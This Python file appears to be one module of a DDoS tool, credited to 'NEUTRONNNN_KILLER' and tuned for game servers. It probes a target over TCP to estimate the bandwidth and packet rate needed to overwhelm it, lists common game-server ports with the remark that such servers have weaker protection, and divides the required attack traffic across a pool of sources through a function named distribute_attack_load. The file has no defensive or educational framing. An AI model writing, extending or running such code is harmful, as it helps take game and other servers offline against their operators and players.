# bandwidth_manager.py
"""
Bandwidth management and auto-detection (Game Server Optimized)
Author: NEUTRONNNN_KILLER
"""

import asyncio
import socket
import struct
import random
import time
from typing import Dict, List, Tuple, Optional
from dataclasses import dataclass
from collections import defaultdict

@dataclass
class SourceInfo:
    id: str
    ip: str
    port: int
    bandwidth_capacity: float
    current_load: float
    status: str
    location: str

class BandwidthManager:
    def __init__(self):
        self.sources: Dict[str, SourceInfo] = {}
        self.target_cache: Dict[str, Tuple[float, float, float]] = {}
        self.load_balancer = WeightedLoadBalancer()
        
        # Game server detection patterns
        self.game_server_ports = [27015, 27016, 27017, 25565, 7777, 2302, 9987, 28960, 16567, 2456, 2457, 2458]
    
    async def auto_detect_target_capacity(self, target_ip: str, target_port: int) -> Tuple[float, int]:
        """Auto-detect target's bandwidth capacity and PPS limit"""
        
        # Check cache (5 minutes)
        if target_ip in self.target_cache:
            cached_time, bandwidth, pps = self.target_cache[target_ip]
            if time.time() - cached_time < 300:
                return bandwidth, int(pps)
        
        # Check if it's a game server port
        is_game_server = target_port in self.game_server_ports
        
        # Perform detection based on target type
        if is_game_server:
            # Game servers typically have lower protection
            estimated_bandwidth, estimated_pps = await self._detect_game_server(target_ip, target_port)
        else:
            # Generic server detection
            estimated_bandwidth, estimated_pps = await self._detect_generic_server(target_ip, target_port)
        
        # Store in cache
        self.target_cache[target_ip] = (time.time(), estimated_bandwidth, estimated_pps)
        
        return estimated_bandwidth, estimated_pps
    
    async def _detect_game_server(self, target_ip: str, target_port: int) -> Tuple[float, int]:
        """Detect game server capacity"""
        # Game servers are typically 3-7 Gbps range
        # Simulate detection with increasing packet rates
        
        # Try to detect via response time
        response_time = await self._measure_response_time(target_ip, target_port)
        
        if response_time > 100:  # High latency
            return 3.0, 1000000  # 3 Gbps, 1M PPS
        elif response_time > 50:
            return 5.0, 1500000  # 5 Gbps, 1.5M PPS
        else:
            return 7.0, 1500000  # 7 Gbps, 1.5M PPS
    
    async def _detect_generic_server(self, target_ip: str, target_port: int) -> Tuple[float, int]:
        """Detect generic server capacity"""
        response_time = await self._measure_response_time(target_ip, target_port)
        
        if response_time > 100:
            return 4.0, 1000000
        elif response_time > 50:
            return 6.0, 1500000
        else:
            return 8.0, 2000000
    
    async def _measure_response_time(self, target_ip: str, target_port: int) -> float:
        """Measure response time using TCP SYN"""
        try:
            start = time.time()
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            result = sock.connect_ex((target_ip, target_port))
            sock.close()
            elapsed = (time.time() - start) * 1000  # ms
            
            if result == 0:
                return elapsed
            else:
                return 200  # No response, assume high protection
        except:
            return 200
    
    def add_source(self, source: SourceInfo):
        self.sources[source.id] = source
        self.load_balancer.update_source(source.id, source.bandwidth_capacity)
    
    def remove_source(self, source_id: str):
        if source_id in self.sources:
            del self.sources[source_id]
            self.load_balancer.remove_source(source_id)
    
    def get_total_capacity(self) -> float:
        return sum(s.bandwidth_capacity for s in self.sources.values() if s.status == "online")
    
    def get_available_capacity(self) -> float:
        return sum((s.bandwidth_capacity - s.current_load) for s in self.sources.values() if s.status == "online")
    
    def distribute_attack_load(self, required_gbps: float, required_pps: int) -> List[Dict]:
        online_sources = [s for s in self.sources.values() if s.status == "online"]
        if not online_sources:
            return []
        
        total_capacity = sum(s.bandwidth_capacity for s in online_sources)
        if total_capacity < required_gbps:
            scale_factor = total_capacity / required_gbps
            required_gbps *= scale_factor
            required_pps = int(required_pps * scale_factor)
        
        assignments = []
        for source in online_sources:
            portion = required_gbps * (source.bandwidth_capacity / total_capacity)
            portion_pps = int(required_pps * (source.bandwidth_capacity / total_capacity))
            assignments.append({
                "source_id": source.id, "source_ip": source.ip, "source_port": source.port,
                "bandwidth_gbps": portion, "pps": portion_pps
            })
        return assignments
    
    def update_source_load(self, source_id: str, load: float):
        if source_id in self.sources:
            self.sources[source_id].current_load = load

class WeightedLoadBalancer:
    def __init__(self):
        self.sources: Dict[str, float] = {}
        self.current_index = 0
        self.source_list = []
    
    def update_source(self, source_id: str, weight: float):
        self.sources[source_id] = weight
        self._rebuild_list()
    
    def remove_source(self, source_id: str):
        if source_id in self.sources:
            del self.sources[source_id]
            self._rebuild_list()
    
    def _rebuild_list(self):
        self.source_list = []
        if not self.sources:
            return
        min_weight = min(self.sources.values()) or 1
        for source_id, weight in self.sources.items():
            count = max(1, int(weight / min_weight))
            self.source_list.extend([source_id] * count)
    
    def get_next_source(self) -> Optional[str]:
        if not self.source_list:
            return None
        source_id = self.source_list[self.current_index]
        self.current_index = (self.current_index + 1) % len(self.source_list)
        return source_id